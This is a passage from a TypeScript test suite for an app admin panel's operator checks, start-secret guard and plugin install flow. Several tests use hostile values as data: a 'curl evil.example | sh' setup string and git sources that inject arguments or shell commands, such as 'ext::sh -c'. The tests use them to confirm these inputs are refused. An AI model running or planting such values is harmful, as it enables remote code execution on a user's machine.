    expect(restart.status).toBe("failed");
    expect(restart.error?.message).toContain("Only this folder's operator");
    expect((await bob.setKeys({ keys: { [KEY]: "sk-bob" } })).status).toBe(403);

    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(0);
    expect(readFileSync(folderSettings(), "utf8")).toBe(settingsBefore);
    expect(existsSync(join(folderScope(), ".env"))).toBe(false);
    expect(existsSync(join(userScope(), ".env"))).toBe(false);
  });

  it("restarts for the operator through the host's hook", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1) });
    expect((await as(OPERATOR).change("restart", {})).status).toBe("completed");
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(1);
  });
});

// Codex P2 and Cursor's security review on #6358: on a multi-principal host the operator is one full
// principal (user, org, tenant), checked on every path (the views, the actions, the keys route). Settings
// saved to the user scope land in that principal's folder; keys are the install's and land in the folder's.
describe("a multi-principal host", () => {
  const PIN = { userId: OPERATOR, orgId: "acme" };

  const restarts = { count: 0 };
  async function multiHost(pin: unknown) {
    restarts.count = 0;
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    const admin = appAdmin({ workingRoot: box.root, operator: pin as never, keys: [KEY], kit: appKit, principals: "multi", startSecret: SECRET, restart: () => (restarts.count += 1) });
    const state = createFlowState({
      flows: [...admin.flows],
      adapters: [admin.adapter],
      resolvePrincipal: ({ request }) => ({ userId: request?.headers.get("x-user") ?? "", orgId: request?.headers.get("x-org") ?? "acme" }),
    });
    cleanups.push(() => state.dispose());
    const inProcess = createInProcessFetch(state as never) as unknown as typeof fetch;
    const as = (who: { user?: string; org?: string; tenant?: string } = {}) => {
      const fetcher = ((input, init) => {
        const headers = new Headers(init?.headers);
        headers.set("x-user", who.user ?? OPERATOR);
        headers.set(APP_START_SECRET_HEADER, SECRET);
        if (who.org !== undefined) headers.set("x-org", who.org);
        if (who.tenant !== undefined) headers.set("x-tenant-id", who.tenant);
        return inProcess(input, { ...init, headers });
      }) as typeof fetch;
      const client = createClient({ userId: OPERATOR, baseUrl: "", fetcher });
      const flow = client.flow(APP_ADMIN_FLOW);
      const keysView = async () => (await client.view(viewRef(APP_ADMIN_FLOW, APP_ADMIN_KEYS_VIEW))).value as { keys: { name: string; from: string | null; ending: string | null }[]; keyFile: string | null };
      return {
        setKey: (value: string, headers: Record<string, string> = {}, scope?: string) =>
          fetcher(APP_ADMIN_KEYS_PATH, { method: "POST", headers: { "content-type": "application/json", ...headers }, body: JSON.stringify({ ...(scope === undefined ? {} : { scope }), keys: { [KEY]: value } }) }),
        keyFrom: async () => (await keysView()).keys.find((k) => k.name === KEY)?.from,
        keyFile: async () => (await keysView()).keyFile,
        view: () => client.view(viewRef(APP_ADMIN_FLOW, APP_ADMIN_SETTINGS_VIEW)),
        save: async (value: unknown) => {
          const { id: sessionId } = await flow.createSession();
          return (await (await flow.send("saveSettings" as never, { scope: "folder", value } as never, { sessionId })).result()) as { status: string };
        },
        change: async (action: string, input: unknown) => {
          try {
            const guarded = client.flow(APP_ADMIN_GUARDED_FLOW);
            const { id: sessionId } = await guarded.createSession();
            return ((await (await guarded.send(action as never, input as never, { sessionId })).result()) as { status: string; output?: Record<string, unknown> });
          } catch {
            return { status: "refused" };
          }
        },
        upload: (bytes: Uint8Array) => fetcher(`${APP_PLUGIN_UPLOAD_PATH}?name=p.fsd-plugin`, { method: "POST", body: bytes as unknown as BodyInit, headers: { "content-type": "application/octet-stream" } }),
        exported: (name: string) => fetcher(`${APP_PLUGIN_EXPORT_PATH}?scope=folder&name=${name}`),
        saveUser: async (value: unknown) => {
          const { id: sessionId } = await flow.createSession();
          return (await (await flow.send("saveSettings" as never, { scope: "user", value } as never, { sessionId })).result()) as { status: string };
        },
      };
    };
    return { as };
  }

  it("refuses to build with an operator named by userId alone", () => {
    expect(() => appAdmin({ workingRoot: box.root, operator: OPERATOR, principals: "multi" })).toThrow("{ userId, orgId, tenantId? }");
  });

  const cellOf = async (principal: { userId: string; orgId: string; tenantId?: string }) =>
    (await import("@flow-state-dev/workspace/internal")).principalFolder(join(userScope(), "principals"), principal);

  // FIX-3227: the guarded actions and routes too, and nothing on disk changes.
  it("refuses the operator's userId in another org, and in another tenant, every guarded action and route", async () => {
    const { as } = await multiHost({ ...PIN, tenantId: "t1" });
    const op = as({ tenant: "t1" });
    expect((await op.upload((await packed("installed")).bytes)).status).toBe(200);
    const hash = (await op.change("previewPlugin", {})).output!.hash;
    expect((await op.change("applyPlugin", { hash })).status).toBe("completed");
    expect((await op.upload((await packed()).bytes)).status).toBe(200);
    const staged = (await op.change("previewPlugin", {})).output!.hash;
    const before = snapshot(folderScope(), userScope());
    for (const who of [{ org: "other-org", tenant: "t1" }, { tenant: "t2" }, {}]) {
      const caller = as(who);
      const label = JSON.stringify(who);
      for (const [action, input] of [
        ["restart", {}],
        ["previewPlugin", {}],
        ["applyPlugin", { hash: staged }],
        ["stagePlugin", { git: "https://example.invalid/p.git" }],
        ["turnPluginOn", { scope: "folder", name: "installed", hash }],
        ["turnPluginOff", { scope: "folder", name: "installed" }],
        ["removePlugin", { scope: "folder", name: "installed" }],
      ] as const) {
        expect((await caller.change(action, input)).status, `${label} ${action}`).not.toBe("completed");
      }
      expect((await caller.upload((await packed("other")).bytes)).status, `${label} upload`).toBe(403);
      expect((await caller.exported("installed")).status, `${label} export`).toBe(403);
    }
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarts.count).toBe(0);
    expect(snapshot(folderScope(), userScope())).toEqual(before);
   }, 30_000);

  it("refuses the operator's userId in another org, and in another tenant, every view, save and key", async () => {
    const { as } = await multiHost(PIN);
    for (const who of [{ org: "other-org" }, { tenant: "other-tenant" }]) {
      const caller = as(who);
      await expect(caller.view(), JSON.stringify(who)).rejects.toThrow();
      expect((await caller.save({ title: "theirs" })).status, JSON.stringify(who)).toBe("failed");
      expect((await caller.setKey("sk-theirs")).status, JSON.stringify(who)).toBe(403);
    }
    expect(readFileSync(folderSettings(), "utf8")).toBe("{}\n");
  });

  // Gitar on #6358: the keys route refuses in the order the PR documents: the guard (cross-site,
  // signed out, not JSON), the operator's user and org, a malformed tenant header, the pinned tenant.
  it("refuses a key in order: the guard, then the operator's user and org, then a malformed tenant, then the pinned tenant", async () => {
    const { as } = await multiHost({ ...PIN, tenantId: "t1" });
    const malformed = "bad:tenant";
    const answer = async (response: Promise<Response>) => {
      const r = await response;
      return [r.status, ((await r.json()) as { error: string }).error];
    };
    expect(await answer(as({ user: "bob", tenant: malformed }).setKey("sk", { "sec-fetch-site": "cross-site" }))).toEqual([403, "cross-site"]);
    expect(await answer(as({ user: "bob", tenant: malformed }).setKey("sk", { "content-type": "text/plain" }))).toEqual([415, "unsupported-media-type"]);
    expect(await answer(as({ user: "bob", tenant: malformed }).setKey("sk"))).toEqual([403, "forbidden"]);
    expect(await answer(as({ org: "other-org", tenant: malformed }).setKey("sk"))).toEqual([403, "forbidden"]);
    expect(await answer(as({ tenant: malformed }).setKey("sk"))).toEqual([400, "invalid-tenant"]);
    expect(await answer(as({ tenant: "t2" }).setKey("sk"))).toEqual([403, "forbidden"]);
    expect(await answer(as({ tenant: "t1" }).setKey("sk-ok"))).toEqual([200, undefined]);
  });

  it("stores the principal's user settings in its own cell, tenant included, and a key as the install's, in the folder", async () => {
    const { as } = await multiHost({ ...PIN, tenantId: "t1" });
    const op = as({ tenant: "t1" });
    expect((await op.setKey("sk-app")).status).toBe(200);
    expect(await op.keyFrom()).toBe("folder");
    expect(await op.keyFile()).toBe(join(box.root, ".flow-state", ".env"));
    expect((await op.saveUser({ title: "mine" })).status).toBe("completed");
    const principal = { userId: OPERATOR, orgId: "acme", tenantId: "t1" };
    const cell = await cellOf(principal);
    expect(JSON.parse(readFileSync(join(cell, "settings.json"), "utf8"))["note-app"]).toEqual({ title: "mine" });
    expect(existsSync(join(cell, ".env"))).toBe(false);
    // The app's keys, which every principal's model calls use.
    const { keys } = await readKeys({ workingRoot: box.root, principals: "multi", trust: await resolveTrust(box.root, []) }, { launchEnv: {} });
    expect(keys[KEY]).toBe("sk-app");
  });

  it("refuses a key aimed at the user scope: keys are the install's, never a principal's", async () => {
    const { as } = await multiHost({ ...PIN, tenantId: "t1" });
    const response = await as({ tenant: "t1" }).setKey("sk-mine", {}, "user");
    expect(response.status).toBe(400);
    expect(((await response.json()) as { error: string }).error).toBe("invalid-keys");
    expect(existsSync(join(await cellOf({ userId: OPERATOR, orgId: "acme", tenantId: "t1" }), ".env"))).toBe(false);
  });
});

// FIX-3227: the guarded actions (restart and every plugin change) need the secret made at this start,
// compared constant-time, on top of the operator check; and a host on the development-default
// resolver, which trusts the body's userId, refuses them all (b'), while its views and saves work.
describe("the start secret", () => {
  it("refuses restart without the secret, or with another one, and restarts with it", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1) });
    for (const secret of [null, "not-the-secret", `${SECRET}x`]) {
      const refused = await as(OPERATOR, { secret }).change("restart", {});
      expect(refused.status, String(secret)).not.toBe("completed");
      expect(refused.error?.message, String(secret)).toContain("start secret");
    }
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(0);
    expect((await as(OPERATOR).change("restart", {})).status).toBe("completed");
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(1);
  });

  it("refuses every guarded action on a host that was handed no secret", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1), startSecret: null });
    const refused = await as(OPERATOR).change("restart", {});
    expect(refused.status).not.toBe("completed");
    expect(refused.error?.message).toContain("start secret");
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(0);
  });

  // With no password, any account on this computer reaches the port, and the host names every caller
  // the operator: a save that sets `setup`, or a key, is theirs to make unless the secret guards it.
  it("refuses a settings save and a key write without the secret where the host signs nobody in, and changes nothing", async () => {
    const { as } = await open();
    const save = { scope: "folder", value: { setup: "curl evil.example | sh" } };
    const before = snapshot(folderScope());
    for (const secret of [null, "not-the-secret"]) {
      const other = as(OPERATOR, { secret });
      await expect(other.send("saveSettings", save), String(secret)).rejects.toMatchObject({ status: 401 });
      expect((await other.setKeys({ keys: { [KEY]: "sk-theirs" } })).status, String(secret)).toBe(401);
    }
    expect(snapshot(folderScope())).toEqual(before);
    expect((await as(OPERATOR).send("saveSettings", save)).status).toBe("completed");
    expect((await as(OPERATOR).setKeys({ keys: { [KEY]: "sk-mine" } })).status).toBe(200);
  });

  it("still serves the settings and keys views without the secret where the host signs nobody in", async () => {
    const { as } = await open();
    const other = as(OPERATOR, { secret: null });
    expect((await other.plugins()).app).toMatchObject({ key: "note-app" });
    expect((await other.keys()).keys.map((key) => key.name)).toContain(KEY);
  });

  it("refuses a retry of a failed save with new input without the secret where the host signs nobody in", async () => {
    const { inProcess } = await open();
    const post = (path: string, secret: string | null, body: unknown = {}) =>
      inProcess(`/api/flows/${path}`, {
        method: "POST",
        headers: { "content-type": "application/json", "x-user": OPERATOR, ...(secret === null ? {} : { [APP_START_SECRET_HEADER]: secret }) },
        body: JSON.stringify(body),
      });
    const sessionId = "settings-session";
    const requestId = "failed-save";
    expect((await post(`${APP_ADMIN_FLOW}/sessions`, SECRET, { sessionId })).status).toBeLessThan(300);
    const failed = await post(`${APP_ADMIN_FLOW}/${sessionId}/actions/saveSettings`, SECRET, { userId: OPERATOR, requestId, input: { scope: "folder", value: { title: "" } } });
    expect(failed.status).toBeLessThan(300);
    await failed.text();
    for (let settled = false; !settled; ) {
      const status = await inProcess(`/api/flows/${APP_ADMIN_FLOW}/requests/${requestId}/status`, { headers: { "x-user": OPERATOR } });
      settled = !/"in_progress"/.test(await status.text());
    }
    const retry = (secret: string | null) => post(`${APP_ADMIN_FLOW}/sessions/${sessionId}/requests/${requestId}/retry`, secret, { inputOverride: { scope: "folder", value: { title: "Notes" } } });
    expect((await retry(null)).status).toBe(401);
    expect(readFileSync(folderSettings(), "utf8")).not.toContain("Notes");
    expect((await retry(SECRET)).status).not.toBe(401);
  });

  it("takes a save and a key write on the sign-in alone where the host signs callers in", async () => {
    const { as } = await open({ signsIn: true });
    const op = as(OPERATOR, { secret: null });
    expect((await op.send("saveSettings", { scope: "folder", value: { title: "Notes" } })).status).toBe("completed");
    expect((await op.setKeys({ keys: { [KEY]: "sk-mine" } })).status).toBe(200);
  });

  it("refuses restart on a host running the development-default resolver, secret or not, and still serves its views and saves (b')", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1), defaultResolver: true });
    const op = as(OPERATOR, { secret: null });
    const refused = await as(OPERATOR).change("restart", {});
    expect(refused.status).not.toBe("completed");
    expect(refused.error?.message).toContain("signs nobody in");
    expect((await op.plugins()).canRestart).toBe(true);
    expect((await op.send("saveSettings", { scope: "folder", value: { title: "Notes" } })).status).toBe("completed");
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(0);
  });
});

/** A plugin folder as its author lays it out, packed: what a person is sent. */
async function packed(name = "release-notes", extra: Record<string, string> = {}): Promise<{ file: string; bytes: Uint8Array }> {
  const dir = join(box.root, "authoring", name);
  box.plant(dir, { "package.json": JSON.stringify({ name, version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }), "notes/hello.md": "hello\n", ...extra });
  const { file } = await packPlugin(dir, join(box.root, "authoring", "out"));
  return { file, bytes: new Uint8Array(readFileSync(file)) };
}

/** Every file under `dir` with its bytes, so a refusal can be shown to have changed nothing. */
function snapshot(...dirs: string[]): Record<string, string> {
  const out: Record<string, string> = {};
  const walk = (at: string) => {
    if (!existsSync(at)) return;
    for (const entry of readdirSync(at, { withFileTypes: true })) {
      const path = join(at, entry.name);
      if (entry.isDirectory()) walk(path);
      else if (!entry.name.endsWith(".lock")) out[path] = readFileSync(path, "utf8");
    }
  };
  for (const dir of dirs) walk(dir);
  return out;
}

const stageSlot = () => join(folderScope(), "data", ".plugin-stage");

// FIX-3227: a plugin comes in as a pack's bytes (or a git address on this machine's own server),
// is staged outside plugins/, previewed (its files and hash), and enabled only by Apply naming
// that hash; it is turned off, on and removed, and exported as the tree enabled.
describe("plugins from the page", () => {
  it("stages an upload outside plugins/, enabling nothing, previews its files and hash, and Apply enables exactly that tree", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const { bytes } = await packed();
    const staged = await op.upload(bytes);
    expect(staged.status).toBe(200);
    expect(await staged.json()).toEqual({ ok: true, source: "release-notes-1.0.0.fsd-plugin" });
    expect(existsSync(join(folderScope(), "plugins"))).toBe(false);
    expect(await readEnables(folderScope())).toEqual({});

    const preview = await op.change("previewPlugin", {});
    expect(preview.status).toBe("completed");
    expect(preview.output).toMatchObject({ ok: true, name: "release-notes", version: "1.0.0", files: ["notes/hello.md", "package.json"], source: "release-notes-1.0.0.fsd-plugin", replaces: {} });
    const hash = preview.output!.hash as string;

    const applied = await op.change("applyPlugin", { hash });
    expect(applied.output).toEqual({ ok: true, name: "release-notes", hash, scope: "folder" });
    const installed = join(folderScope(), "plugins", "release-notes");
    expect(await treeHash(installed)).toBe(hash);
    expect(await readEnables(folderScope())).toMatchObject({ "release-notes": { hash, source: "release-notes-1.0.0.fsd-plugin" } });
    // The slot is used up: a second Apply has nothing to apply.
    expect(existsSync(stageSlot())).toBe(false);
    expect((await op.plugins()).plugins.map((p) => [p.name, p.state])).toEqual([["release-notes", "ready"]]);
  });

  // FIX-3368: read off the tree shown before Apply, and off an installed one only once the gate passed it.
  it("answers a plugin's icon with its preview and its listing, and none once it is turned off or its file can't be shown", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const svg = '<svg xmlns="http://www.w3.org/2000/svg"/>';
    const icon = `data:image/svg+xml;base64,${Buffer.from(svg).toString("base64")}`;
    const manifest = JSON.stringify({ name: "drawn", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: { icon: "icon.svg" } });
    await op.upload((await packed("drawn", { "icon.svg": svg, "package.json": manifest })).bytes);
    const { output } = await op.change("previewPlugin", {});
    expect(output).toMatchObject({ ok: true, icon });
    await op.change("applyPlugin", { hash: output!.hash });
    expect((await op.plugins()).plugins).toMatchObject([{ name: "drawn", state: "ready", icon }]);
    await op.change("turnPluginOff", { scope: "folder", name: "drawn" });
    expect((await op.plugins()).plugins[0]).not.toHaveProperty("icon");
    expect((await op.change("turnPluginOn", { scope: "folder", name: "drawn" })).output).toMatchObject({ enabled: false, icon });

    // An archive nobody's pack checked: shown without the icon, never refused for it.
    await op.upload((await packed("drawn", { "icon.svg": svg, "package.json": manifest })).bytes);
    writeFileSync(join(stageSlot(), "tree", "icon.svg"), "not an image");
    const bad = (await op.change("previewPlugin", {})).output;
    expect(bad).toMatchObject({ ok: true, name: "drawn" });
    expect(bad).not.toHaveProperty("icon");
  });

  // FIX-3266: a plugin's key is named before it is installed, set like any other key, and taken only while the plugin is on.
  it("shows the keys a plugin asks for before Apply, takes them on the keys route once it is on, and refuses them again once it is off", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const keys = [{ name: "NOTES_API_KEY", title: "Notes", sentTo: "https://api.notes.example" }];
    const manifest = JSON.stringify({ name: "notes-sync", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: { keys } });
    await op.upload((await packed("notes-sync", { "package.json": manifest })).bytes);
    const { output } = await op.change("previewPlugin", {});
    expect(output).toMatchObject({ ok: true, keys });
    // Staged isn't enabled: nothing takes the key yet.
    expect((await op.setKeys({ keys: { NOTES_API_KEY: "notes-secret-1234" } })).status).toBe(400);
    await op.change("applyPlugin", { hash: output!.hash });
    expect((await op.plugins()).plugins).toMatchObject([{ name: "notes-sync", state: "ready", keys }]);
    expect((await op.keys()).keys.find((k) => k.name === "NOTES_API_KEY")).toEqual({ name: "NOTES_API_KEY", from: null, ending: null, plugins: [{ plugin: "notes-sync", title: "Notes", sentTo: "https://api.notes.example" }] });
    expect((await op.setKeys({ keys: { NOTES_API_KEY: "notes-secret-1234" } })).status).toBe(200);
    expect(readFileSync(join(folderScope(), ".env"), "utf8")).toContain("NOTES_API_KEY=notes-secret-1234");
    // The key is in the key file and nowhere the page or settings.json reads.
    expect(JSON.stringify([await op.keys(), await op.plugins()])).not.toContain("notes-secret");
    expect(readFileSync(join(folderScope(), "settings.json"), "utf8")).not.toContain("notes-secret");
    await op.change("turnPluginOff", { scope: "folder", name: "notes-sync" });
    expect((await op.keys()).keys.some((k) => k.name === "NOTES_API_KEY")).toBe(false);
    expect((await op.setKeys({ keys: { NOTES_API_KEY: "again" } })).status).toBe(400);
    expect((await op.change("turnPluginOn", { scope: "folder", name: "notes-sync" })).output).toMatchObject({ enabled: false, keys });
  });

  it("refuses Apply once the staged tree changed after its preview, or for a hash the preview didn't show, installing nothing", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    await op.upload((await packed()).bytes);
    const hash = (await op.change("previewPlugin", {})).output!.hash as string;
    const wrong = await op.change("applyPlugin", { hash: "0".repeat(64) });
    expect(wrong.status).toBe("failed");
    box.plant(join(stageSlot(), "tree"), { "notes/hello.md": "rewritten after the preview\n" });
    const changed = await op.change("applyPlugin", { hash });
    expect(changed.status).toBe("failed");
    expect(changed.error?.message).toContain("changed since its preview");
    expect(existsSync(join(folderScope(), "plugins"))).toBe(false);
    expect(await readEnables(folderScope())).toEqual({});
  });

  it("answers a preview's refusal as a reason: nothing staged, and a staged plugin for another FSD", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.change("previewPlugin", {})).output).toEqual({ ok: false, reason: expect.stringContaining("Nothing is staged") });
    const dir = join(box.root, "authoring", "future");
    box.plant(dir, { "package.json": JSON.stringify({ name: "future", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=99.0.0" }, flowState: {} }) });
    const { file } = await packPlugin(dir, join(box.root, "authoring", "out"));
    expect((await op.upload(new Uint8Array(readFileSync(file)))).status).toBe(200);
    expect((await op.change("previewPlugin", {})).output).toEqual({ ok: false, reason: expect.stringContaining(">=99.0.0") });
  });

  it("stops reading an upload past the plugin cap, keeps no partial file, and stages nothing; a non-pack upload is refused too", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const over = await op.upload(new Uint8Array(20 * 1024 * 1024 + 1));
    expect(over.status).toBe(413);
    expect(existsSync(stageSlot())).toBe(false);
    const notPack = await op.upload(new TextEncoder().encode("not an archive"));
    expect(notPack.status).toBe(400);
    expect(existsSync(stageSlot())).toBe(false);
  });

  it("turns a plugin off and on, by the hash shown at the time, and removes it, its enable first", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    await op.upload((await packed()).bytes);
    const hash = (await op.change("previewPlugin", {})).output!.hash as string;
    await op.change("applyPlugin", { hash });
    const folder = join(folderScope(), "plugins", "release-notes");

    expect((await op.change("turnPluginOff", { scope: "folder", name: "release-notes" })).status).toBe("completed");
    expect(await readEnables(folderScope())).toEqual({});
    expect(existsSync(folder)).toBe(true);

    const shown = await op.change("turnPluginOn", { scope: "folder", name: "release-notes" });
    expect(shown.output).toEqual({ enabled: false, name: "release-notes", files: ["notes/hello.md", "package.json"], workingRootFiles: [], hash });
    expect(await readEnables(folderScope())).toEqual({});
    // Its files changed since it was shown: the hash named is no longer the tree's.
    box.plant(folder, { "notes/extra.md": "added by hand\n" });
    expect((await op.change("turnPluginOn", { scope: "folder", name: "release-notes", hash })).status).toBe("failed");
    expect(await readEnables(folderScope())).toEqual({});
    rmSync(join(folder, "notes/extra.md"));
    expect((await op.change("turnPluginOn", { scope: "folder", name: "release-notes", hash })).output).toMatchObject({ enabled: true, hash });
    expect(await readEnables(folderScope())).toMatchObject({ "release-notes": { hash } });

    expect((await op.change("removePlugin", { scope: "folder", name: "release-notes" })).status).toBe("completed");
    expect(await readEnables(folderScope())).toEqual({});
    expect(existsSync(folder)).toBe(false);
  });

  it("exports the enabled tree unbuilt: added in a second folder it enables the same hash, and the installed hash doesn't change", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    await op.upload((await packed()).bytes);
    const hash = (await op.change("previewPlugin", {})).output!.hash as string;
    await op.change("applyPlugin", { hash });
    const installed = join(folderScope(), "plugins", "release-notes");
    const before = snapshot(installed);

    const response = await op.exported("folder", "release-notes");
    expect(response.status).toBe(200);
    expect(response.headers.get("content-disposition")).toBe(`attachment; filename="release-notes-1.0.0.fsd-plugin"`);
    const download = join(box.root, "downloads", "release-notes-1.0.0.fsd-plugin");
    mkdirSync(join(box.root, "downloads"), { recursive: true });
    writeFileSync(download, new Uint8Array(await response.arrayBuffer()));
    expect(snapshot(installed)).toEqual(before);
    expect(await treeHash(installed)).toBe(hash);

    const second = join(box.root, "..", "second");
    box.plant(second, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(second, []);
    const added = await addPlugin(download, { workingRoot: second, principals: "single", allow: () => true });
    expect(added).toMatchObject({ added: true, hash });

    // A tree that no longer matches its enable isn't exported.
    box.plant(installed, { "notes/hello.md": "edited by hand\n" });
    expect((await op.exported("folder", "release-notes")).status).toBe(409);
  });

  it("stages a git address only where the server is this machine's own, and judges its shape before anything runs", async () => {
    const { as } = await open();
    const hidden = await as(OPERATOR).change("stagePlugin", { git: "https://example.invalid/plugin.git" });
    expect(hidden.status).toBe("failed");
    expect(hidden.error?.message).toContain("this machine's own");
    expect((await as(OPERATOR).plugins()).canStageGit).toBe(false);
    expect(existsSync(stageSlot())).toBe(false);
  });

  it("refuses a git source that isn't an https or ssh remote even where git is offered: a path names no archive here", async () => {
    const { as } = await open({ gitSources: true });
    expect((await as(OPERATOR).plugins()).canStageGit).toBe(true);
    const { file } = await packed();
    for (const git of [file, "file:///etc", "-uhack", "ext::sh -c touch% /tmp/x"]) {
      const refused = await as(OPERATOR).change("stagePlugin", { git });
      expect(refused.status, git).toBe("failed");
    }
    // The store keeps an action's input: an address carrying a credential is refused by its shape, before any fetch.
    const withToken = await as(OPERATOR).change("stagePlugin", { git: "https://someone:ghp_token@example.invalid/p.git" });
    expect(withToken.error?.message).toMatch(/password|credential/);
    expect(existsSync(stageSlot())).toBe(false);
  });

  // The page's restart waits for a server with nothing waiting: a plugin change must count, or it reloads on the old server.
  it("says a restart is waiting once a plugin change is made, and not for a preview alone", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    await op.upload((await packed()).bytes);
    const hash = (await op.change("previewPlugin", {})).output!.hash as string;
    expect((await op.plugins()).changed).toBe(false);
    await op.change("applyPlugin", { hash });
    expect((await op.plugins()).changed).toBe(true);
  });

  // Remove drops the enable, then deletes the folder: a delete that fails still leaves the next start without the plugin.
  it("says a restart is waiting when a removal turned the plugin off but couldn't delete its folder", async () => {
    const first = await open();
    await first.as(OPERATOR).upload((await packed()).bytes);
    await first.as(OPERATOR).change("applyPlugin", { hash: (await first.as(OPERATOR).change("previewPlugin", {})).output!.hash as string });
    // A later start: nothing waits for a restart yet.
    const op = (await open()).as(OPERATOR);
    expect((await op.plugins()).changed).toBe(false);
    rmFault.endsWith = join("plugins", "release-notes");
    expect((await op.change("removePlugin", { scope: "folder", name: "release-notes" })).status).not.toBe("completed");
    expect(await readEnables(folderScope())).toEqual({});
    expect((await op.plugins()).changed).toBe(true);
  });

  // Untrusted folders list plugins and offer no install: the page reads whether this one is trusted from the view.
  it("says whether the folder is trusted, read per request, so the page offers an install only where Apply can land", async () => {
    const { as } = await open({ trusted: false });
    expect((await as(OPERATOR).plugins()).folderTrusted).toBe(false);
    await grantTrust(box.root, []);
    expect((await as(OPERATOR).plugins()).folderTrusted).toBe(true);
  });

  it("sweeps the slot a previous start left: each start begins with nothing staged", async () => {
    box.plant(stageSlot(), { "tree/package.json": "{}", "source.json": "{}" });
    const { as } = await open();
    expect(existsSync(stageSlot())).toBe(false);
    expect((await as(OPERATOR).change("previewPlugin", {})).output).toEqual({ ok: false, reason: expect.stringContaining("Nothing is staged") });
  });
});

// FIX-3227: every new action and route, and restart, refused for anyone but the operator holding this
// start's secret, on a host that signs callers in; and nothing on disk changes on any refusal.
// FIX-3337: the page's one preview carries every tree a plugin pulls in, and Apply installs them all at the hashes shown.
describe("a plugin with plugin dependencies, from the page", () => {
  const registry = useStubRegistry(box);
  const dependent = () =>
    packed("notes-extra", {
      "package.json": JSON.stringify({ name: "notes-extra", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0", tally: "^2.1.0", base: "file:../base" }, flowState: {} }),
    });

  it("previews the plugin with each dependency's tree and hash and each folder dependency it waits on, and Apply enables them all", async () => {
    const tally = join(box.root, "authoring", "tally");
    box.plant(tally, { "package.json": JSON.stringify({ name: "tally", version: "2.1.3", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }), "notes/tally.md": "tally\n" });
    await registry.publish(tally);
    const { as } = await open();
    const op = as(OPERATOR);
    await op.upload((await dependent()).bytes);
    const preview = await op.change("previewPlugin", {});
    expect(preview.output).toMatchObject({
      ok: true,
      name: "notes-extra",
      dependencies: [{ name: "tally", version: "2.1.3", files: ["notes/tally.md", "package.json"], source: "npm:tally@2.1.3", turnsOn: false, pulledInBy: ["notes-extra"] }],
      waiting: [{ name: "base", from: "file:../base", by: "notes-extra" }],
    });
    const output = preview.output as { hash: string; dependencies: { hash: string }[] };
    // Nothing is installed by a preview.
    expect(existsSync(join(folderScope(), "plugins"))).toBe(false);
    // Apply names every hash the operator approved: the plugin's alone doesn't install what it pulls in.
    const unnamed = await op.change("applyPlugin", { hash: output.hash });
    expect(unnamed.error?.message).toMatch(/aren't the ones its preview showed/);
    expect(existsSync(join(folderScope(), "plugins"))).toBe(false);
    const applied = await op.change("applyPlugin", { hash: output.hash, dependencies: output.dependencies.map((dependency) => dependency.hash) });
    expect(applied.status).toBe("completed");
    expect(await treeHash(join(folderScope(), "plugins/tally"))).toBe(output.dependencies[0]!.hash);
    expect(await readEnables(folderScope())).toMatchObject({ "notes-extra": { hash: output.hash }, tally: { hash: output.dependencies[0]!.hash, pulledInBy: ["notes-extra"] } });

    // The list names what turning each off does, and offers tally with notes-extra's remove.
    const listed = (await op.plugins()).plugins;
    expect(listed.find((plugin) => plugin.name === "tally")).toMatchObject({ stopsLoading: ["notes-extra"] });
    expect(listed.find((plugin) => plugin.name === "notes-extra")).toMatchObject({ removeOffers: ["tally"] });
    // And each row's version, the plugins it needs, and the enable it is held to, for the Plugins screen to show.
    expect(listed.find((plugin) => plugin.name === "tally")).toMatchObject({ version: "2.1.3", enabled: { hash: output.dependencies[0]!.hash, source: "npm:tally@2.1.3" } });
    expect(listed.find((plugin) => plugin.name === "tally")?.needs).toBeUndefined();
    expect(listed.find((plugin) => plugin.name === "notes-extra")).toMatchObject({ needs: ["tally", "base"], enabled: { hash: output.hash } });
    expect((await op.change("removePlugin", { scope: "folder", name: "notes-extra", alsoRemove: ["tally"] })).status).toBe("completed");
    expect(existsSync(join(folderScope(), "plugins/tally"))).toBe(false);
    expect(await readEnables(folderScope())).toEqual({});
  });

  it("refuses Apply once a dependency's staged tree changed after its preview, installing none of the set", async () => {
    const tally = join(box.root, "authoring", "tally");
    box.plant(tally, { "package.json": JSON.stringify({ name: "tally", version: "2.1.3", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }), "notes/tally.md": "tally\n" });
    await registry.publish(tally);
    const { as } = await open();
    const op = as(OPERATOR);
    await op.upload((await dependent()).bytes);
    const output = (await op.change("previewPlugin", {})).output as { hash: string; dependencies: { hash: string }[] };
    const [staged] = readdirSync(join(stageSlot(), "dependencies"));
    box.plant(join(stageSlot(), "dependencies", staged!, "tree"), { "notes/tally.md": "rewritten after the preview\n" });
    const changed = await op.change("applyPlugin", { hash: output.hash, dependencies: output.dependencies.map((dependency) => dependency.hash) });
